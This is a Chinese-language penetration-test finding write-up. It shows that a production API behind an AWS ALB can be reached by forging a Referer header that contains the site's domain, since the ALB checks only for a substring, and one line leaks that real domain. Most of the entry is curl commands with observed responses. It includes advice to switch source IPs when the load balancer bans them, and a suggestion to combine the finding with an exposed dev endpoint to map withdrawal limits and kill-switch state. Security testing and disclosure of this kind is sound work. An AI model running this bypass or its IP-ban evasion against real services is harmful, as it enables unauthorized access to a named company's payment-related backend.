# api.<主域> AWS ALB 的 403 访问控制仅校验 Referer 子串 —— 伪造即直连玩家后端
# 形态：生产入口 api.<主域> 前置 AWS ALB，任意路径默认返回固定 403（listener 固定响应）
# 时间：2026-11-07（task#55，finding_id=376）

## 前置条件
# - 能访问 https://api.<主域>:443（HTTPS，AWS ALB）
# - 无需任何 Cookie / Token / 签名
# - 识别特征：默认响应 server: awselb/2.0，content-length: 520，HTML "403 Forbidden"

## ① 基线对照（证明存在边缘拦截）
curl -sk --noproxy '*' -o /dev/null -D - "https://api.<主域>/api/v1/user" \
  | grep -iE '^(HTTP|server|content-length)'
# 实测：HTTP/2 403 / server: awselb/2.0 / content-length: 520

## ② 伪造本站 Referer（绕过）
curl -sk --noproxy '*' -H 'Referer: https://<主域>/' "https://api.<主域>/api/v1/user"
# 实测：HTTP/2 401 + application/json
# {"data":{},"errors":{"statusCode":401,"error":"InvalidToken","code":3025,
#  "message":"Your session has expired, please log in again"}}
# 说明请求已穿过 ALB，由后端 player 应用（Express）作答

## ③ 判定校验口径：子串包含，而非同源
# 3a 第三方域名、不含主域 → 仍被 ALB 拦
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  -H 'Referer: https://evil.com/' "https://api.<主域>/api/v1/user"
# 实测：403
# 3b 第三方域名 + 查询串里塞主域 → 放行
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  -H 'Referer: https://evil.com/?x=<主域>' "https://api.<主域>/api/v1/user"
# 实测：401（与 ② 一致，再证为 Referer 中 "prizeriot.com" 子串匹配）

## 判据总结
# 403 + 520B + awselb  →  带 Referer 后出现后端 JSON / 非 awselb 响应  =  绕过成立

## 影响范围（实测可达面）
# - 后端 /api/v1/* 全部路由可公网直连，不必再走前端 /api/proxy
# - 业务层仍要求有效会话：匿名可得 401 InvalidToken (code=3025)，不是未授权数据泄露
# - 与 dev-api 条目（dev-api.<主域> 未授权 /api/v1/settings）配合，可把 dev 上读到的
#   提现限额（minAmount/sameCardWithdrawalLimit/maxAmountWithoutRequest/
#   GLOBAL_DAILY_WITHDRAWAL_ALLOWED）与 KILL_SWITCH 状态对应到生产后端同构路由

## 失败常见原因
# - 带 Referer 仍 403：Referer 里没有目标主域子串（注意别写成 <主域> 的 IP 或漏协议外的主机）
# - 403 但长度不是 520（如 118B）：来源 IP 被 ALB 封禁，换出口再测（参见 kb 697 fake-ip/ALB 封 IP）
# - 带 Referer 后返回 HTML 大页面/404：打到了前端 SPA 兜底或 Host 不对，确认 API 主机名与挂载前缀
# - 全部 403 且 server 非 awselb：可能是另一层 CDN/WAF，先做基线识别再判绕过
# - 走平台代理时落到不同 ALB 边缘，建议 --noproxy '*' 直连复测

## 边界（如实记录）
# 本条只绕过了边缘访问控制，未取得任何会话/商户凭证，也未触发任何提现或资金下发；
# 资金面仍需在业务层补齐有效会话或签名材料后另行验证。
